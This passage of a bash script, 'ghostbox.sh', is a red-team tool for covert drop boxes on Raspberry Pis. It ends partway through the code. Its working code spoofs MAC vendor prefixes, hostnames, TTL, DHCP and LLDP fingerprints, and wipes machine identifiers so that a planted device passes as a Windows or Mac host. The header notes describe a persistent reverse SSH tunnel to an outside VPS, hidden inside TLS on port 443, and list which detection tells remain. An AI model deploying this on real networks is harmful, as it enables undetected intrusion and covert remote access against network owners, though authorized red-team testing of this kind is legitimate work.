#!/usr/bin/env bash
# ghostbox.sh - drop-box fingerprint control for red-team engagements
# Target platform: Kali Linux on Raspberry Pi (ARM64)
#
# ============================================================================
# STATUS
# ============================================================================
# Ready for supervised testing on sacrificial hardware. Run the acceptance
# loop in TESTING twice before a client site.
#
# ============================================================================
# TEAM NOTES - read once, then keep this file in the runbook
# ============================================================================
# ONE FRESH KALI PER BOX. No imaging step. Every box gets its own install, so
# machine-id, DUID and SSH host keys are unique without extra work. Cost is
# one first-boot cycle per box; that is the price of never having two boxes
# that are byte-identical on the wire.
#
# RUN ON THE SECOND BOOT, NOT THE FIRST. Kali ARM expands the root filesystem
# and self-reboots on first boot, and generates SSH host keys during it.
# Running earlier gives half-built state and silently skips host-key rotation.
# `check` hard-fails until host keys exist and a default route is up.
#
# GET NETWORK BEFORE APPLY. lldpd, autossh and tshark are needed. That first
# lease goes out with the factory Pi MAC and a stock fingerprint, so build on
# a lab port, never on the target network.
#
# GET THE FILE ONTO THE BOX VIA THE FAT BOOT PARTITION. Mount /dev/sdX1 while
# the card is in the reader, copy to /boot/firmware/, unmount. FAT has no exec
# bit, so run `bash ghostbox.sh`, never `./ghostbox.sh`. If the file ever
# touches Windows: sed -i 's/\r$//' ghostbox.sh  (check also fails on CRLF).
#
# REPEATABILITY IS PRESETS, NOT IMAGES. Build one preset per engagement shape
# and the per-box command is a single line with no drift:
#   ghostbox.sh apply --preset acme-mac -y
#
# A BOTCHED TEST COSTS ONE REFLASH, NOT A BRICK. Re-applying on an active
# engagement exits 4 from the CLI by design; use --force to layer a change.
# From the TUI you are simply asked whether to layer.
#
# ============================================================================
# STUNNEL - read before using --stunnel
# ============================================================================
# --stunnel wraps the SSH transport in TLS so egress sees an opaque TLS
# session to 443 instead of "SSH-2.0-OpenSSH_9.x Debian" on 22.
#
# This only works if the VPS side is already listening. Required on the VPS:
#   1. stunnel in server mode, accept 0.0.0.0:443, connect 127.0.0.1:22
#   2. a certificate (self-signed is fine, the client does not verify)
#   3. sshd on the VPS reachable on loopback
#
# Without that the tunnel falls back to plain SSH on 443. Still better than
# 22 because it survives most egress filters, but DPI sees the SSH banner.
# Set --vps-port to whatever the VPS actually listens on.
#
# Host keys: the unit passes -o HostKeyAlias=<vps>, so the key is stored under
# the real name even though the socket goes to 127.0.0.1. Pre-seed
# known_hosts before deploying or accept-new takes whatever answers first.
#
# ============================================================================
# WORKFLOW
# ============================================================================
#   1. flash clean Kali, boot, let first-boot expansion finish, let it reboot
#   2. put the box on the lab network, apt-get install the packages
#   3. recon: choose OUI and hostname to blend into, build a preset
#   4. ./ghostbox.sh check --profile <p> --enable-bootcheck   # must exit 0
#   5. ./ghostbox.sh apply --preset <name> --dry-run          # read the plan
#   6. ./ghostbox.sh apply --preset <name> -y                 # verify runs
#   7. ./ghostbox.sh verify --quick                           # second look
#   8. sync && systemctl poweroff
#   9. deploy, power on at the target
#
# ============================================================================
# PERSISTENCE
# ============================================================================
# Persists: MAC (udev .link + fallback unit), hostname, /etc/hosts, TTL,
# timestamps, DHCP fingerprint, LLDP, machine-id, SSH host keys, tunnel.
#
# Does NOT persist: the DUID (deliberately deleted, a fresh one is minted at
# next boot) and the lease (the target assigns a new one, which is the point).
#
# After power-on confirm with:
#   journalctl -u ghostbox-bootcheck -b     (if --enable-bootcheck used)
#   ip -br link show <iface>                (must not be dc:a6:32 etc.)
#   sysctl net.ipv4.ip_default_ttl
#
# ============================================================================
# KNOWN TELLS
# ============================================================================
#   p0f / nmap -O      still Linux. TCP option ordering and window scaling
#                      need a userspace stack or kernel patch.
#   OUI vs baseline    an Apple prefix on a port that was a Pi yesterday is
#                      suspicious in an inventory with history.
#   802.1X / MAB       a spoofed MAC breaks MAB unless enrolled.
#   tunnel beacon      persistent outbound connection, ~1 packet/minute.
#   no SMB/NetBIOS     a "Windows" box that never speaks SMB is thin.
#   interface naming   eth0 vs end0 differs across Pi models and kernels.
#                      Keep each card paired with the model it was built on.
#
# ============================================================================
# TESTING - acceptance loop, run twice on spare hardware
# ============================================================================
#   1 check exits 0
#   2 apply --dry-run, read the plan
#   3 apply -y, verify passes
#   4 reboot, check boot log and ip -br link, MAC must be the spoofed one
#   5 repeat 2-4, prove idempotency
#   6 revert -y, reboot, factory MAC/hostname/hosts restored
#   7 two boxes on one switch, no duplicate-MAC warnings
#   8 NIC unplugged and a Wi-Fi-only Zero 2 W, degraded paths
#
# Commands:
#   apply | verify | revert | status | check | profiles | preset | history | menu
#
# Every flag below has an equivalent in the menu (run with no arguments).
#
# Apply options:
#   -p, --profile NAME     windows | mac | macos | linux | generic | custom
#       --preset NAME      load a preset first (flags still override)
#       --paranoid         strongest settings + post-apply verify
#   -i, --iface IFACE      interface (default: wired, autodetected)
#   -m, --mac MAC          explicit MAC, or 'random'
#       --oui XX:XX:XX     pin the vendor prefix
#   -H, --hostname NAME    explicit hostname, or 'auto'
#       --ttl N            override TTL
#       --ts on|off        override TCP timestamps
#       --backend B        auto | networkd | dhclient | dhcpcd | nm
#       --identity / --no-identity    rotate machine-id, DUID, SSH host keys
#       --lldp / --no-lldp            advertise LLDP
#       --dhcp / --no-dhcp
#       --tunnel / --no-tunnel
#       --vps HOST --vps-user U --vps-port P --rport P --lport P --key PATH
#       --stunnel          wrap the tunnel transport in TLS (see above)
#       --seed N           deterministic MAC/hostname (default: per-box random)
#       --engagement NAME  label for the manifest
#       --enable-bootcheck install a boot-time state check that logs
#       --no-persist       skip systemd units and the .link file
#       --dry-run          print the plan, change nothing
#       --force            layer onto an active engagement
#
# Global: -y/--yes  -q/--quiet  -v/--verbose  -h/--help
#
# Exit: 0 ok  1 error  2 usage  3 preflight  4 conflict  5 verify failed

set -Eeuo pipefail
IFS=$'\n\t'
umask 077

readonly PROG=${0##*/}
readonly SELF=$(readlink -f "${BASH_SOURCE[0]}")
readonly STATE_ROOT=/var/lib/ghostbox
readonly PRESET_DIR=/etc/ghostbox/presets
readonly CURRENT_FILE=$STATE_ROOT/current
readonly MAC_UNIT=/etc/systemd/system/ghostbox-mac.service
readonly BOOT_UNIT=/etc/systemd/system/ghostbox-bootcheck.service
readonly TUNNEL_UNIT=/etc/systemd/system/stealth-tunnel.service
readonly STUNNEL_UNIT=/etc/systemd/system/ghostbox-stunnel.service
readonly STUNNEL_CONF=/etc/stunnel/ghostbox.conf
readonly NETD_FILE=/etc/systemd/network/10-ghostbox.network
readonly LINK_FILE=/etc/systemd/network/10-ghostbox.link
readonly NM_CONF=/etc/NetworkManager/conf.d/99-ghostbox.conf
readonly SYSCTL_FILE=/etc/sysctl.d/90-stealth.conf
readonly LLDP_CONF=/etc/lldpd.conf
readonly LOG_FILE=/var/log/ghostbox.log
readonly BOOT_LOG=/var/log/ghostbox-boot.log
readonly LOCK_FILE=/run/ghostbox.lock
readonly DHCP_CD_CONF=/etc/dhcpcd.conf
readonly DHCP_CLIENT_CONF=/etc/dhcp/dhclient.conf
readonly INSTALLED_SELF=/usr/local/sbin/ghostbox

readonly OUI_APPLE="00:1b:63 3c:07:54 a4:83:e7 f0:18:98 8c:85:90 bc:92:6b d0:81:7a 00:23:df"
readonly OUI_WINDOWS="00:14:22 3c:d9:2b 00:59:07 1c:39:47 2c:56:dc 44:37:e6 70:5a:0f"
readonly OUI_LINUX="d4:be:d9 a0:48:1c e8:6a:64 3c:52:82 54:ee:75"
readonly OUI_PI="dc:a6:32 e4:5f:01 d8:3a:dd 2c:cf:67 b8:27:eb"

readonly PRL_WINDOWS="1,3,6,15,31,33,43,44,46,47,119,121,249,252"
readonly PRL_MACOS="1,3,6,15,119,95,252,44,46"
readonly PRL_LINUX="1,3,6,12,15,28,42"

CMD=menu
YES=0; QUIET=0; VERBOSE=0; DRY=0; FORCE=0; PERSIST=1; BOOTCHECK=0
JSON=0; PARANOID=0; IDENTITY=1; LLDP=1; STUNNEL=0; QUICK=0; MENU_MODE=0
ENGAGEMENT=''; ENG_ID=''; ENG_PATH=''; PROFILE=${PROFILE-}; PRESET=${PRESET-}
IFACE=${IFACE-}; MAC=${MAC-}; OUI=${OUI-}; HOST=${HOST-}
MAC_EXPLICIT=0; BACKEND_EFF=${BACKEND_EFF-}
TTL_OVERRIDE=${TTL_OVERRIDE-}; TS_OVERRIDE=${TS_OVERRIDE-}
SPOOF_DHCP=${SPOOF_DHCP-}; BACKEND=${BACKEND-}
SETUP_SSH=${SETUP_SSH-}; VPS_HOST=${VPS_HOST-}; VPS_USER=${VPS_USER-}
VPS_PORT=${VPS_PORT-}; RPORT=${RPORT-}; LPORT=${LPORT-}; SSH_KEY=${SSH_KEY-}
SEED=${SEED-}; REVERT_ID=${REVERT_ID-}

# ---------------------------------------------------------------- output ----
_log() { [[ -n ${LOG_FILE:-} ]] && printf '%s [%s] %s\n' "$(date -Is)" "$1" "$2" >>"$LOG_FILE" 2>/dev/null || true; }
say()  { (( QUIET )) || printf '%s\n' "$*"; _log info "$*"; }
ok()   { (( QUIET )) || printf '      ok: %s\n' "$*"; _log ok "$*"; }
note() { (( QUIET )) || printf '      %s\n' "$*"; }
warn() { printf 'WARN: %s\n' "$*" >&2; _log warn "$*"; }
dbg()  { (( VERBOSE )) && { printf 'debug: %s\n' "$*" >&2; _log debug "$*"; }; return 0; }

die()       { printf 'ERROR: %s\n' "$*" >&2; _log err "$*"; exit 1; }
die_usage() { printf 'ERROR: %s (try --help)\n' "$*" >&2; exit 2; }
die_pre()   { printf 'PREFLIGHT: %s\n' "$*" >&2; exit 3; }

trap 'printf "ERROR: %s failed at line %s\n" "${BASH_SOURCE[0]}" "$LINENO" >&2' ERR
trap 'printf "\n"; exit 130' INT TERM

usage() { awk 'NR > 1 && /^#/ { sub(/^# ?/, ""); print; next } NR > 1 { exit }' "$SELF"; }

# --------------------------------------------------------------- helpers ----
ask() {
    local var=$1 msg=$2 def=${3-} in=''
    (( QUIET )) || printf '%s' "$msg" >&2
    if IFS= read -r in; then :; else printf '\n' >&2; in=$def; fi
    [[ -z $in ]] && in=$def
    printf -v "$var" '%s' "$in"
}

confirm() { (( YES )) && return 0; local a; ask a "$1 [y/N]: " N; [[ ${a,,} == y* ]]; }
require_root() { [[ ${EUID:-$(id -u)} -eq 0 ]] || die "must run as root: sudo $PROG"; }
need()    { command -v "$1" >/dev/null 2>&1; }

json_esc() { printf '%s' "$1" | sed -e 's/\\/\\\\/g' -e 's/"/\\"/g'; }
is_wireless() { [[ -d /sys/class/net/$1/wireless ]]; }

default_iface() {
    local d
    d=$(ip -4 route show default 2>/dev/null |
        awk '{ for (i = 1; i <= NF; i++) if ($i == "dev") { print $(i + 1); exit } }')
    if [[ -n $d ]] && ! is_wireless "$d"; then printf '%s' "$d"; return 0; fi
    local i
    for i in /sys/class/net/*; do
        i=${i##*/}
        [[ $i == lo ]] && continue
        is_wireless "$i" && continue
        [[ $(cat "/sys/class/net/$i/carrier" 2>/dev/null || printf 0) == 1 ]] && { printf '%s' "$i"; return 0; }
    done
    [[ -n $d ]] && printf '%s' "$d"
    return 0
}

valid_iface()  { ip link show dev "$1" >/dev/null 2>&1; }
get_mac()      { cat "/sys/class/net/$1/address"; }
valid_mac()    { [[ ${1-} =~ ^([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}$ ]]; }
valid_oui()    { [[ ${1-} =~ ^[0-9a-fA-F]{2}:[0-9a-fA-F]{2}:[0-9a-fA-F]{2}$ ]]; }
mac_is_unicast() { local f=${1%%:*}; (( (0x$f & 0x01) == 0 )); }
valid_port()   { [[ ${1-} =~ ^[0-9]+$ ]] && (( 1 <= $1 && $1 <= 65535 )); }
valid_label()  { [[ ${1-} =~ ^[A-Za-z0-9][A-Za-z0-9_.-]{0,63}$ ]]; }

valid_hostname() {
    local h=$1
    (( ${#h} >= 1 && ${#h} <= 253 )) || return 1
    [[ $h =~ ^[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?(\.[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?)*$ ]]
}

pick_from() { local IFS=$' \t\n'; local -a a=($1); printf '%s' "${a[$(( RANDOM % ${#a[@]} ))]}"; }
rand_bytes3() { printf '%02x:%02x:%02x' $(( RANDOM & 0xff )) $(( RANDOM & 0xff )) $(( RANDOM & 0xff )); }
random_la_mac() { printf '%02x:%s' $(( (RANDOM & 0xfc) | 0x02 )) "$(rand_bytes3)"; }
rand_hex() { local i n=$1; for ((i = 0; i < n; i++)); do printf '%x' $(( RANDOM & 0xf )); done; }

seed_rng() {
    if [[ -z $SEED ]]; then
        SEED=$(od -An -N2 -tu2 /dev/urandom | tr -d ' ')
        SEED=$(( SEED & 0x7fff ))
    fi
    [[ $SEED =~ ^[0-9]+$ ]] || die_usage "seed must be numeric"
    RANDOM=$SEED
    dbg "rng seed $SEED"
}

is_pi_oui() {
    local oui=${1:0:8} o
    for o in $OUI_PI; do [[ ${oui,,} == "$o" ]] && return 0; done
    return 1
}

yn() { [[ ${1-} == 1 || ${1-} == Y ]] && printf yes || printf no; }

# -------------------------------------------------------------- profiles ----
profile_get() {
    case $1:$2 in
        windows:ttl)   printf '128' ;;
        windows:ts)    printf '0' ;;
        windows:dhcp)  printf 'windows' ;;
        windows:ouis)  printf '%s' "$OUI_WINDOWS" ;;
        windows:hosts) printf 'DESKTOP-%04X' $(( RANDOM & 0xffff )) ;;
        windows:sysdesc) printf 'Microsoft Windows 10 Enterprise 10.0.19045' ;;
        windows:portdesc) printf 'Intel(R) Ethernet Connection I219-LM' ;;
        mac:ttl)       printf '64' ;;
        mac:ts)        printf '1' ;;
        mac:dhcp)      printf 'macos' ;;
        mac:ouis)      printf '%s' "$OUI_APPLE" ;;
        mac:hosts)     pick_from 'MacBook-Pro.local MacBook-Air.local Mac-mini.local iMac.local' ;;
        mac:sysdesc)   printf 'Darwin Kernel Version 23.4.0: root:xnu-10063.101.15~2/RELEASE_ARM64_T6000' ;;
        mac:portdesc)  printf 'en0' ;;
        linux:ttl)     printf '64' ;;
        linux:ts)      printf '1' ;;
        linux:dhcp)    printf 'linux' ;;
        linux:ouis)    printf '%s' "$OUI_LINUX" ;;
        linux:hosts)   printf 'ubuntu-%04x' $(( RANDOM & 0xffff )) ;;
        linux:sysdesc) printf 'Linux 6.5.0-27-generic #28-Ubuntu SMP PREEMPT_DYNAMIC' ;;
        linux:portdesc) printf 'enp0s31f6' ;;
        generic:ttl)   printf '64' ;;
        generic:ts)    printf '0' ;;
        generic:dhcp)  printf 'stock' ;;
        generic:ouis)  printf '' ;;
        generic:hosts) printf 'host-%04x' $(( RANDOM & 0xffff )) ;;
        generic:sysdesc) printf 'Linux 6.5.0' ;;
        generic:portdesc) printf '%s' "$IFACE" ;;
        *)             return 1 ;;
    esac
}

profile_list() {
    cat <<'EOF'
Profiles:

  windows   MSFT 5.0 vendor class, Windows request list, TTL 128,
            timestamps off, DESKTOP-XXXX, consumer PC OUI, Windows
            LLDP sysdescr, Intel port description.
  mac       Apple OUI, Apple request list (incl. LDAP/WPAD), TTL 64,
            timestamps on, MacBook-Pro.local, Darwin sysdescr, en0.
            Fingerprint only, still Linux at the TCP layer. Alias: macos.
  linux     Real laptop OUI, Linux request list, TTL 64, ubuntu-xxxx.
  generic   No vendor class, stock DHCP, TTL 64, host-xxxx.
  custom    Flags only.

Backends: networkd (best control, unmanages from NM), dhclient, dhcpcd,
nm (cannot set the request list). Use --backend networkd on Kali Pis.
EOF
}

resolve_profile() {
    local p=${PROFILE:-windows}
    [[ $p == macos ]] && p=mac
    [[ $p == custom ]] || profile_get "$p" ttl >/dev/null || die_usage "unknown profile: $p"
    PROFILE=$p
}

# -------------------------------------------------------------- identity ----
identity_apply() {
    local d=$ENG_PATH mid
    say "identity: machine-id, DUID, SSH host keys"
    (( DRY )) && { note "would rotate identity material"; return 0; }

    install -d -m 0700 "$d/identity"
    if [[ -f /etc/machine-id ]]; then cp -a /etc/machine-id "$d/identity/machine-id.bak"; fi
    if [[ -f /var/lib/dbus/machine-id ]]; then cp -a /var/lib/dbus/machine-id "$d/identity/dbus-machine-id.bak"; fi
    if compgen -G '/etc/ssh/ssh_host_*' >/dev/null; then
        mkdir -p "$d/identity/ssh"
        cp -a /etc/ssh/ssh_host_* "$d/identity/ssh/"
    fi

    mid=$(rand_hex 32)
    printf '%s\n' "$mid" >/etc/machine-id
    chmod 0444 /etc/machine-id
    install -d -m 0755 /var/lib/dbus
    printf '%s\n' "$mid" >/var/lib/dbus/machine-id
    chmod 0444 /var/lib/dbus/machine-id

    # DUID stores: deleting these mints a fresh DUID from the new machine-id
    # at the next boot. This is the cross-engagement correlator teams forget.
    rm -f /var/lib/dhcpcd/duid /var/lib/dhcpcd5/duid /var/lib/systemd/network/duid 2>/dev/null || true
    rm -f /var/lib/NetworkManager/dhclient-*.lease /var/lib/dhcp/dhclient*.leases 2>/dev/null || true

    if [[ -x /usr/bin/ssh-keygen ]] && compgen -G '/etc/ssh/ssh_host_*' >/dev/null; then
        rm -f /etc/ssh/ssh_host_*
        ssh-keygen -A >/dev/null 2>&1 || warn "ssh host key regeneration failed"
        systemctl try-restart ssh.service >/dev/null 2>&1 || true
    fi
    ok "machine-id $mid, DUID cleared, host keys regenerated"
    note "machine-id finalises on reboot, DUID at next lease"
}

identity_revert() {
    local d=$ENG_PATH
    [[ -n $d && -d $d/identity ]] || return 0
    if [[ -f $d/identity/machine-id.bak ]]; then cp -a "$d/identity/machine-id.bak" /etc/machine-id; fi
    if [[ -f $d/identity/dbus-machine-id.bak ]]; then cp -a "$d/identity/dbus-machine-id.bak" /var/lib/dbus/machine-id; fi
    if [[ -d $d/identity/ssh ]]; then
        rm -f /etc/ssh/ssh_host_*
        cp -a "$d/identity/ssh/." /etc/ssh/ 2>/dev/null || true
        systemctl try-restart ssh.service >/dev/null 2>&1 || true
    fi
    ok "identity restored"
}

# ------------------------------------------------------------------ LLDP ----
lldp_apply() {
    need lldpd || { warn "lldpd absent (apt-get install -y lldpd), LLDP skipped"; return 0; }
    say "LLDP: $(profile_get "$PROFILE" sysdesc)"
    (( DRY )) && { note "would write $LLDP_CONF"; return 0; }
    if [[ -f $LLDP_CONF ]]; then cp -a "$LLDP_CONF" "$ENG_PATH/lldpd.conf.bak"; fi
    {
        printf '# ghostbox managed\n'
        printf 'configure system hostname "%s"\n' "$HOST"
        printf 'configure system description "%s"\n' "$(profile_get "$PROFILE" sysdesc)"
        printf 'configure system capabilities station\n'
        printf 'configure lldp portidsubtype local %s "%s"\n' "$IFACE" "$(profile_get "$PROFILE" portdesc)"
    } >"$LLDP_CONF"
    systemctl enable --now lldpd.service >/dev/null 2>&1 || warn "could not start lldpd"
    systemctl try-restart lldpd.service >/dev/null 2>&1 || true
    ok "advertising as $(profile_get "$PROFILE" portdesc)"
}

lldp_revert() {
    local d=$ENG_PATH
    systemctl disable --now lldpd.service >/dev/null 2>&1 || true
    if [[ -n $d && -f $d/lldpd.conf.bak ]]; then cp -a "$d/lldpd.conf.bak" "$LLDP_CONF"
    else rm -f "$LLDP_CONF"; fi
    ok "lldpd stopped"
}

# --------------------------------------------------------------- backends ----
detect_backend() {
    if systemctl is-active --quiet systemd-networkd 2>/dev/null &&
       compgen -G '/etc/systemd/network/*.network' >/dev/null; then printf 'networkd'; return 0; fi
    if systemctl is-active --quiet dhcpcd 2>/dev/null && [[ -f $DHCP_CD_CONF ]]; then printf 'dhcpcd'; return 0; fi
    if systemctl is-active --quiet NetworkManager 2>/dev/null; then printf 'nm'; return 0; fi
    if need dhclient && [[ -f $DHCP_CLIENT_CONF ]]; then printf 'dhclient'; return 0; fi
    printf 'none'
}

resolve_backend() {
    local b=${BACKEND:-auto}
    [[ $b == auto ]] && b=$(detect_backend)
    case $b in
        networkd) need systemctl || die "networkd backend needs systemd" ;;
        dhclient) need dhclient || die "dhclient not installed" ;;
        dhcpcd)   [[ -f $DHCP_CD_CONF ]] || die "dhcpcd backend needs $DHCP_CD_CONF" ;;
        nm)       need nmcli || die "nm backend needs nmcli" ;;
        none)     : ;;
        *)        die_usage "unknown backend: $b" ;;
    esac
    BACKEND_EFF=$b
}

nm_manages() {
    need nmcli || return 1
    local s
    s=$(nmcli -g GENERAL.STATE dev show "$IFACE" 2>/dev/null || true)
    [[ -n $s && $s != *unmanaged* ]]
}

# The runtime `nmcli dev set managed no` is lost on reboot; persist it.
nm_unmanage_persist() {
    (( DRY )) && return 0
    install -d -m 0755 "$(dirname "$NM_CONF")"
    printf '[keyfile]\nunmanaged-devices=interface-name:%s\n' "$IFACE" >"$NM_CONF"
    chmod 0644 "$NM_CONF"
    nmcli dev set "$IFACE" managed no >/dev/null 2>&1 || warn "could not unmanage $IFACE"
}

nm_remanage() {
    local d=$ENG_PATH
    if [[ -n $d && -f $d/nm_conf.bak ]]; then cp -a "$d/nm_conf.bak" "$NM_CONF"
    else rm -f "$NM_CONF"; fi
    need nmcli && nmcli dev set "$IFACE" managed yes >/dev/null 2>&1 || true
    systemctl try-restart NetworkManager >/dev/null 2>&1 || true
}

# ----------------------------------------------------------- network ops ----
set_mac_raw() {
    local iface=$1 mac=$2 cur
    ip link set dev "$iface" down
    if ! ip link set dev "$iface" address "$mac"; then
        ip link set dev "$iface" up || true
        return 1
    fi
    ip link set dev "$iface" up
    sleep 0.4
    cur=$(get_mac "$iface")
    [[ ${cur,,} == "${mac,,}" ]]
}

renew_lease() {
    local iface=$1
    (( DRY )) && { note "would renew lease on $iface"; return 0; }
    case ${BACKEND_EFF:-none} in
        networkd) systemctl restart systemd-networkd 2>/dev/null || true ;;
        dhcpcd)   systemctl restart dhcpcd 2>/dev/null || true ;;
        dhclient) dhclient -r "$iface" >/dev/null 2>&1 || true
                  dhclient "$iface" >/dev/null 2>&1 || true ;;
        nm)       nmcli con up "$(nm_conn)" >/dev/null 2>&1 || true ;;
    esac
    ip neigh flush dev "$iface" 2>/dev/null || true
}

nm_conn() { nmcli -g GENERAL.CONNECTION dev show "$IFACE" 2>/dev/null || true; }

update_hosts() {
    local h=$1 alias='' tmp
    [[ $h == *.local ]] && alias=${h%.local}
    tmp=$(mktemp)
    awk -v h="$h" -v a="$alias" '
        /^127\.0\.1\.1[ \t]/ {
            if (!done) { printf "127.0.1.1\t%s", h; if (a != "") printf "\t%s", a; printf "\n"; done = 1 }
            next
        }
        { print }
        END { if (!done) { printf "127.0.1.1\t%s", h; if (a != "") printf "\t%s", a; printf "\n" } }
    ' /etc/hosts >"$tmp"
    cat "$tmp" >/etc/hosts
    rm -f "$tmp"
}

set_hostname() {
    local h=$1
    (( DRY )) && { note "would set hostname $h"; return 0; }
    if need hostnamectl; then hostnamectl set-hostname "$h"; else
        printf '%s\n' "$h" >/etc/hostname; hostname "$h"
    fi
    update_hosts "$h"
    systemctl try-restart avahi-daemon >/dev/null 2>&1 || true
    [[ $(hostname) == "$h" ]]
}

# ----------------------------------------------------------- engagement ----
new_engagement_id() { printf '%s-%04x' "$(date -u +%Y%m%dT%H%M%SZ)" $(( RANDOM & 0xffff )); }
current_id() { cat "$CURRENT_FILE" 2>/dev/null || true; }
eng_dir()    { printf '%s/engagements/%s' "$STATE_ROOT" "$1"; }

manifest_get() {
    local f; f="$(eng_dir "$1")/manifest.env"
    [[ -f $f ]] || return 0
    local v; v=$(grep -m1 "^$2=" "$f" 2>/dev/null | cut -d= -f2-) || return 0
    if [[ -n $v ]]; then eval "printf '%s' $v"; fi
    return 0
}

# Returns 1 if the caller should abort (declined to layer, in menu mode).
open_engagement() {
    local id; id=$(current_id)
    if [[ -n $id ]]; then
        if (( ! FORCE )); then
            if (( MENU_MODE )); then
                confirm "engagement $id is active - layer on top of it?" || return 1
                FORCE=1
            else
                die "engagement $id active (--force to layer, or revert first)" 4
            fi
        fi
        ENG_ID=$id
        dbg "layering onto $ENG_ID"
    else
        ENG_ID=$(new_engagement_id)
        [[ -n $ENGAGEMENT ]] && valid_label "$ENGAGEMENT" && ENG_ID="${ENG_ID}-${ENGAGEMENT}"
        install -d -m 0700 "$(eng_dir "$ENG_ID")"
        printf '%s\n' "$ENG_ID" >"$CURRENT_FILE"
    fi
    ENG_PATH=$(eng_dir "$ENG_ID")
    return 0
}

capture_originals() {
    install -d -m 0700 "$STATE_ROOT/engagements"
    [[ -f $ENG_PATH/original_iface ]] && return 0
    printf '%s\n' "$IFACE"  >"$ENG_PATH/original_iface"
    get_mac "$IFACE"        >"$ENG_PATH/original_mac"
    hostname                >"$ENG_PATH/original_hostname"
    cp -a /etc/hosts "$ENG_PATH/hosts.bak"
    if [[ -f $DHCP_CD_CONF ]]; then cp -a "$DHCP_CD_CONF" "$ENG_PATH/dhcpcd.conf.bak"; fi
    if [[ -f $DHCP_CLIENT_CONF ]]; then cp -a "$DHCP_CLIENT_CONF" "$ENG_PATH/dhclient.conf.bak"; fi
    if [[ -f $NETD_FILE ]]; then cp -a "$NETD_FILE" "$ENG_PATH/network.bak"; fi
    if [[ -f $LINK_FILE ]]; then cp -a "$LINK_FILE" "$ENG_PATH/link.bak"; fi
    if [[ -f $NM_CONF ]]; then cp -a "$NM_CONF" "$ENG_PATH/nm_conf.bak"; fi
    chmod 0600 "$ENG_PATH"/* 2>/dev/null || true
    return 0
}

write_manifest() {
    (( DRY )) && return 0
    {
        printf 'ENG_ID=%q\n'       "$ENG_ID"
        printf 'ENGAGEMENT=%q\n'   "$ENGAGEMENT"
        printf 'APPLIED_AT=%q\n'   "$(date -Is)"
        printf 'OPERATOR=%q\n'     "${SUDO_USER:-root}"
        printf 'PROFILE=%q\n'      "$PROFILE"
        printf 'PRESET=%q\n'       "$PRESET"
        printf 'IFACE=%q\n'        "$IFACE"
        printf 'MAC=%q\n'          "$MAC"
        printf 'OUI=%q\n'          "$OUI"
        printf 'HOSTNAME=%q\n'     "$HOST"
        printf 'TTL=%q\n'          "$TTL_EFF"
        printf 'TIMESTAMPS=%q\n'   "$TS_EFF"
        printf 'DHCP=%q\n'         "$DHCP_KIND"
        printf 'BACKEND=%q\n'      "$BACKEND_EFF"
        printf 'IDENTITY=%q\n'     "$IDENTITY"
        printf 'LLDP=%q\n'         "$LLDP"
        printf 'TUNNEL=%q\n'       "$SETUP_SSH"
        printf 'STUNNEL=%q\n'      "$STUNNEL"
        printf 'VPS_HOST=%q\n'     "$VPS_HOST"
        printf 'VPS_USER=%q\n'     "$VPS_USER"
        printf 'VPS_PORT=%q\n'     "$VPS_PORT"
        printf 'RPORT=%q\n'        "$RPORT"
        printf 'LPORT=%q\n'        "$LPORT"
        printf 'SSH_KEY=%q\n'      "$SSH_KEY"
        printf 'SEED=%q\n'         "$SEED"
        printf 'PERSIST=%q\n'      "$PERSIST"
    } >"$ENG_PATH/manifest.env"
    chmod 0600 "$ENG_PATH/manifest.env"
}

# --------------------------------------------------------------- appliers ----
apply_mac() {
    local mac=$1 cur i ip_bin c prop
    say "MAC $IFACE -> $mac"
    (( DRY )) && { note "would set $mac"; return 0; }

    if nm_manages; then
        c=$(nm_conn)
        if [[ -n $c ]]; then
            prop=ethernet.cloned-mac-address
            is_wireless "$IFACE" && prop=wifi.cloned-mac-address
            nmcli con mod "$c" "$prop" "$mac" >/dev/null 2>&1 || warn "nmcli could not set $prop"
            nmcli con up "$c" >/dev/null 2>&1 || true
            sleep 3
        fi
    fi

    cur=$(get_mac "$IFACE")
    if [[ ${cur,,} != "${mac,,}" ]]; then set_mac_raw "$IFACE" "$mac" || true; fi

    for i in 1 2 3; do
        sleep 1
        cur=$(get_mac "$IFACE")
        if [[ ${cur,,} == "${mac,,}" ]]; then break; fi
    done

    if [[ ${cur,,} != "${mac,,}" ]]; then
        warn "MAC did not hold (got $cur)"
        is_wireless "$IFACE" && warn "brcmfmac is unreliable at MAC spoofing"
        return 1
    fi
    ok "active and stable: $cur"

    (( PERSIST )) || { note "not persisted"; return 0; }

    # Primary persistence: udev .link, applied whenever the device appears.
    # Covers the USB-Ethernet enumeration race on Pi hardware that a boot-time
    # oneshot cannot cover.
    install -d -m 0755 /etc/systemd/network
    install -m 0644 /dev/stdin "$LINK_FILE" <<EOF
# ghostbox managed - applied by udev on every device add
[Match]
OriginalName=$IFACE

[Link]
MACAddress=$mac
EOF

    ip_bin=$(command -v ip)
    install -m 0644 /dev/stdin "$MAC_UNIT" <<EOF
[Unit]
Description=ghostbox stealth MAC fallback
ConditionPathExists=/sys/class/net/$IFACE
After=local-fs.target
Before=network-pre.target network.target dhcpcd.service NetworkManager.service networking.service systemd-networkd.service
Wants=network-pre.target

[Service]
Type=oneshot
RemainAfterExit=yes
ExecStartPre=/bin/sh -c 'n=0; while [ ! -e /sys/class/net/$IFACE ] && [ \$n -lt 30 ]; do sleep 1; n=\$((n+1)); done; [ -e /sys/class/net/$IFACE ]'
ExecStart=-$ip_bin link set dev $IFACE down
ExecStart=$ip_bin link set dev $IFACE address $mac
ExecStart=-$ip_bin link set dev $IFACE up

[Install]
WantedBy=multi-user.target
EOF
    systemctl daemon-reload
    systemctl enable ghostbox-mac.service >/dev/null 2>&1 || warn "could not enable ghostbox-mac"
    ok "persisted via $LINK_FILE"
}

apply_hostname() {
    say "Hostname -> $1"
    if ! set_hostname "$1"; then warn "hostname did not take"; return 1; fi
    (( DRY )) || ok "active: $(hostname)"
}

apply_sysctl() {
    say "sysctl TTL=$TTL_EFF timestamps=$TS_EFF"
    (( DRY )) && { note "would write $SYSCTL_FILE"; return 0; }
    {
        printf '# ghostbox managed\n'
        printf 'net.ipv4.ip_default_ttl = %s\n' "$TTL_EFF"
        printf 'net.ipv4.tcp_timestamps = %s\n' "$TS_EFF"
    } >"$SYSCTL_FILE"
    chmod 0644 "$SYSCTL_FILE"
    sysctl -q -p "$SYSCTL_FILE" 2>/dev/null || warn "some sysctl keys rejected"
